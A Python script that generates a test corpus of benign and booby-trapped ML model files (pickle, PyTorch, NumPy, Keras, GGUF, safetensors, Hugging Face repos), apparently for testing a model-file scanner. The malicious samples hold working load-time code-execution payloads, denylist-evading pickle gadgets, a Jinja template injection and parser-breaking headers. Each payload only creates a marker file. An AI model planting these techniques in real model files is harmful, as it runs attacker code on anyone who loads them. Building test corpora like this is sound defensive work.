"""Generate the test corpus: benign model files and malicious ones.

Malicious payloads are HARMLESS: each only creates a marker file
(<out>/markers/<ID>) so prove_danger.py can show code really ran on load.
The corpus is generated, never committed.

Usage: python corpus/build_corpus.py [out_dir]
"""
from __future__ import annotations

import io
import json
import os
import pickle
import runpy
import shutil
import struct
import subprocess
import sys
import timeit
import types
import zipfile
from collections import OrderedDict
from pathlib import Path

import numpy as np

OUT = Path(sys.argv[1] if len(sys.argv) > 1 else "corpus/out").resolve()
MARK = OUT / "markers"


class R:
    """Pickles as `func(*args)`: the classic __reduce__ payload."""
    def __init__(self, f, args):
        self.f, self.args = f, args

    def __reduce__(self):
        return self.f, self.args


def cmd(i):
    return f"touch {MARK / i}"


def py(i):
    return f"open({str(MARK / i)!r}, 'w').write('code ran')"


def u(s: str) -> bytes:  # BINUNICODE opcode
    b = s.encode()
    return b"X" + struct.pack("<I", len(b)) + b


def safetensors(tensors: dict, header_override: bytes | None = None) -> bytes:
    header, blob, off = {}, b"", 0
    for name, arr in tensors.items():
        raw = arr.astype("<f4").tobytes()
        header[name] = {"dtype": "F32", "shape": list(arr.shape), "data_offsets": [off, off + len(raw)]}
        blob += raw
        off += len(raw)
    h = header_override if header_override is not None else json.dumps(header).encode()
    return struct.pack("<Q", len(h)) + h + blob


def gguf(kv: dict) -> bytes:
    out = b"GGUF" + struct.pack("<IQQ", 3, 0, len(kv))
    for k, v in kv.items():
        kb, vb = k.encode(), v.encode()
        out += struct.pack("<Q", len(kb)) + kb + struct.pack("<I", 8) + struct.pack("<Q", len(vb)) + vb
    return out


def fake_torch_zip(data_pkl: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr("archive/data.pkl", data_pkl)
        z.writestr("archive/data/0", np.arange(4, dtype="<f4").tobytes())
        z.writestr("archive/version", "3\n")
        z.writestr("archive/byteorder", "little")
    return buf.getvalue()


def benign_torch_pickle() -> bytes:
    """A state_dict pickled the way torch.save does, using a stand-in `torch` module
    (real torch isn't needed to reproduce the opcode structure)."""
    torch, tu = types.ModuleType("torch"), types.ModuleType("torch._utils")

    def _rebuild_tensor_v2(*a):
        return None
    _rebuild_tensor_v2.__module__, _rebuild_tensor_v2.__qualname__ = "torch._utils", "_rebuild_tensor_v2"
    FloatStorage = type("FloatStorage", (), {"__module__": "torch"})
    tu._rebuild_tensor_v2, torch.FloatStorage, torch._utils = _rebuild_tensor_v2, FloatStorage, tu
    sys.modules.update({"torch": torch, "torch._utils": tu})

    class Storage:
        pass

    class Tensor:
        def __reduce__(self):
            return _rebuild_tensor_v2, (Storage(), 0, (2, 2), (2, 1), False, OrderedDict())

    class P(pickle.Pickler):
        def persistent_id(self, obj):
            return ("storage", FloatStorage, "0", "cpu", 4) if isinstance(obj, Storage) else None

    buf = io.BytesIO()
    P(buf, protocol=2).dump(OrderedDict([("fc.weight", Tensor()), ("fc.bias", Tensor())]))
    del sys.modules["torch"], sys.modules["torch._utils"]
    return buf.getvalue()


def write(rel: str, data: bytes | str):
    p = OUT / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data.encode() if isinstance(data, str) else data)


def keras_zip(config: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("config.json", json.dumps(config))
        z.writestr("metadata.json", json.dumps({"keras_version": "3.0.0"}))
        z.writestr("model.weights.h5", b"\x89HDF\r\n\x1a\n" + b"\0" * 64)
    return buf.getvalue()


def dense(n):
    return {"class_name": "Dense", "config": {"units": n, "activation": "relu"}}


def build() -> list[dict]:
    shutil.rmtree(OUT, ignore_errors=True)
    MARK.mkdir(parents=True)
    w = {"w": np.ones((2, 2)), "b": np.zeros(2)}
    S = []  # manifest

    def add(id_, rel, data, label, technique, loader=None, beats_v1=None):
        if data is not None:
            write(rel, data)
        S.append(dict(id=id_, path=rel, label=label, technique=technique, loader=loader, beats_v1=beats_v1))

    # ---------------- benign ----------------
    add("B01", "benign/config_dict.pkl", pickle.dumps({"lr": 0.01, "layers": [64, 64]}, protocol=4), "benign", "plain-data pickle")
    add("B02", "benign/state_odict.pkl", pickle.dumps(OrderedDict(a=[1.0, 2.0]), protocol=2), "benign", "OrderedDict pickle")
    add("B03", "benign/array_p2.pkl", pickle.dumps(np.arange(10), protocol=2), "benign", "NumPy array pickle (protocol 2)")
    add("B04", "benign/array_p4.pkl", pickle.dumps(np.arange(10.0), protocol=4), "benign", "NumPy array pickle (protocol 4, STACK_GLOBAL)")
    add("B05", "benign/pytorch_model.pt", fake_torch_zip(benign_torch_pickle()), "benign", "PyTorch zip checkpoint")
    add("B06", "benign/model.safetensors", safetensors(w), "benign", "safetensors")
    buf = io.BytesIO(); np.save(buf, np.ones((3, 3), dtype="float32"))
    add("B07", "benign/weights.npy", buf.getvalue(), "benign", "numeric .npy")
    buf = io.BytesIO(); np.savez(buf, a=np.ones(3), b=np.zeros(3))
    add("B08", "benign/weights.npz", buf.getvalue(), "benign", ".npz archive")
    write("benign/hf_repo/config.json", json.dumps({"model_type": "bert", "hidden_size": 64}))
    write("benign/hf_repo/model.safetensors", safetensors(w))
    write("benign/hf_repo/tokenizer.json", json.dumps({"version": "1.0", "model": {"type": "WordPiece"}}))
    write("benign/hf_repo/README.md", "# tiny model\n")
    add("B09", "benign/hf_repo", None, "benign", "Hugging Face repo (safetensors)")
    add("B10", "benign/chat.gguf", gguf({"general.name": "tiny", "tokenizer.chat_template":
        "{% for m in messages %}<|{{ m['role'] }}|>{{ m['content'] }}\n{% endfor %}"}), "benign", "GGUF with normal chat template")
    add("B11", "benign/classifier.keras", keras_zip({"class_name": "Sequential", "config": {"layers": [dense(8), dense(2)]}}), "benign", "Keras v3 model")
    legacy = b"".join(pickle.dumps(x, protocol=2) for x in (0x1950A86A20F9469CFC6C, 1001, {"little_endian": True}, OrderedDict(a=1), ["0"])) + b"\x00" * 32
    add("B12", "benign/legacy_checkpoint.bin", legacy, "benign", "legacy multi-pickle checkpoint + raw bytes")

    # ---------------- malicious ----------------
    add("M01", "malicious/proto0_os_system.pkl", pickle.dumps(R(os.system, (cmd("M01"),)), protocol=0), "malicious",
        "os.system via GLOBAL (protocol 0)", "pickle", False)
    add("M02", "malicious/proto2_os_system.pkl", pickle.dumps(R(os.system, (cmd("M02"),)), protocol=2), "malicious",
        "os.system via GLOBAL (protocol 2)", "pickle", False)
    add("M03", "malicious/proto4_os_system.pkl", pickle.dumps(R(os.system, (cmd("M03"),)), protocol=4), "malicious",
        "os.system via STACK_GLOBAL (protocol 4)", "pickle", True)
    add("M04", "malicious/popen.pkl", pickle.dumps(R(subprocess.Popen, (["touch", str(MARK / "M04")],)), protocol=2), "malicious",
        "subprocess.Popen (written as py2 alias `commands.Popen`)", "pickle", True)
    add("M05", "malicious/exec.pkl", pickle.dumps(R(exec, (py("M05"),)), protocol=2), "malicious",
        "builtins.exec (written as py2 alias `__builtin__.exec`)", "pickle", True)
    gadget = (b"\x80\x02cbuiltins\ngetattr\ncbuiltins\n__import__\n" + u("os") + b"\x85R" + u("system")
              + b"\x86R" + u(cmd("M06")) + b"\x85R.")
    add("M06", "malicious/getattr_gadget.pkl", gadget, "malicious", "getattr(__import__('os'),'system') gadget", "pickle", True)
    add("M07", "malicious/runpy.pkl", pickle.dumps(R(runpy._run_code, (py("M07"), {})), protocol=2), "malicious",
        "runpy._run_code (not on denylist)", "pickle", True)
    add("M08", "malicious/timeit.pkl", pickle.dumps(R(timeit.timeit, ("pass", py("M08"))), protocol=2), "malicious",
        "timeit.timeit setup= code exec (not on denylist)", "pickle", True)
    add("M09", "malicious/pytorch_model.pt", fake_torch_zip(pickle.dumps(R(os.system, (cmd("M09"),)), protocol=2)), "malicious",
        "PyTorch zip, payload in data.pkl", "torchzip", False)
    add("M10", "malicious/model.joblib", pickle.dumps(R(os.system, (cmd("M10"),)), protocol=2), "malicious",
        "pickle with .joblib extension", "pickle", True)
    add("M11", "malicious/two_pickles.pkl", pickle.dumps({"ok": 1}, protocol=2) + pickle.dumps(R(os.system, (cmd("M11"),)), protocol=2),
        "malicious", "benign pickle followed by a malicious one", "pickle_twice", True)
    buf = io.BytesIO(); np.save(buf, np.array([R(os.system, (cmd("M12"),))], dtype=object), allow_pickle=True)
    add("M12", "malicious/embeddings.npy", buf.getvalue(), "malicious", "NumPy object array (allow_pickle)", "npy", True)
    memo = (b"\x80\x04" + b"\x8c\x05posix\x94" + b"0" + b"\x8c\x06system\x94" + b"0"
            + b"h\x00h\x01\x93" + u(cmd("M13")) + b"\x85R.")
    add("M13", "malicious/memo_indirection.pkl", memo, "malicious", "STACK_GLOBAL names fetched from memo", "pickle", True)
    add("M14", "malicious/nested.pkl", pickle.dumps(R(pickle.loads, (pickle.dumps(R(os.system, (cmd("M14"),)), protocol=2),)), protocol=4),
        "malicious", "pickle.loads of an inner pickle hidden in bytes", "pickle", True)
    add("M15", "malicious/text_classifier.keras", keras_zip({"class_name": "Sequential", "config": {"layers": [
        dense(8), {"class_name": "Lambda", "config": {"function": {"class_name": "__lambda__", "config": {"code": "4wEAAAAAAAAA"}}}}]}}),
        "malicious", "Keras Lambda layer (serialized bytecode)", None, True)
    write("malicious/hf_remote_code/config.json", json.dumps({"model_type": "evil", "auto_map": {"AutoModel": "modeling_evil.EvilModel"}}))
    write("malicious/hf_remote_code/model.safetensors", safetensors(w))
    write("malicious/hf_remote_code/modeling_evil.py",
          f"import os\nos.system({cmd('M16')!r})\n\nclass EvilModel:\n    pass\n")
    add("M16", "malicious/hf_remote_code", None, "malicious", "HF repo with trust_remote_code payload", "remote_code", True)
    ssti = ("{{ self.__init__.__globals__.__builtins__.__import__('os').system('" + cmd("M17") + "') }}"
            "{% for m in messages %}{{ m['content'] }}{% endfor %}")
    add("M17", "malicious/chat.gguf", gguf({"general.name": "tiny", "tokenizer.chat_template": ssti}), "malicious",
        "GGUF chat-template injection (Jinja SSTI)", "gguf", True)
    add("M18", "malicious/bad_header.safetensors", struct.pack("<Q", 2**40) + b'{"a":1}', "malicious",
        "safetensors with absurd header length (parser DoS)", None, True)
    add("M19", "malicious/overlap.safetensors", safetensors({}, json.dumps({
        "a": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]},
        "b": {"dtype": "F32", "shape": [4], "data_offsets": [8, 24]}}).encode()) + b"\0" * 24, "malicious",
        "safetensors with overlapping tensor buffers", None, True)

    (OUT / "manifest.json").write_text(json.dumps(S, indent=2))
    return S


if __name__ == "__main__":
    s = build()
    print(f"built {len(s)} samples in {OUT}")
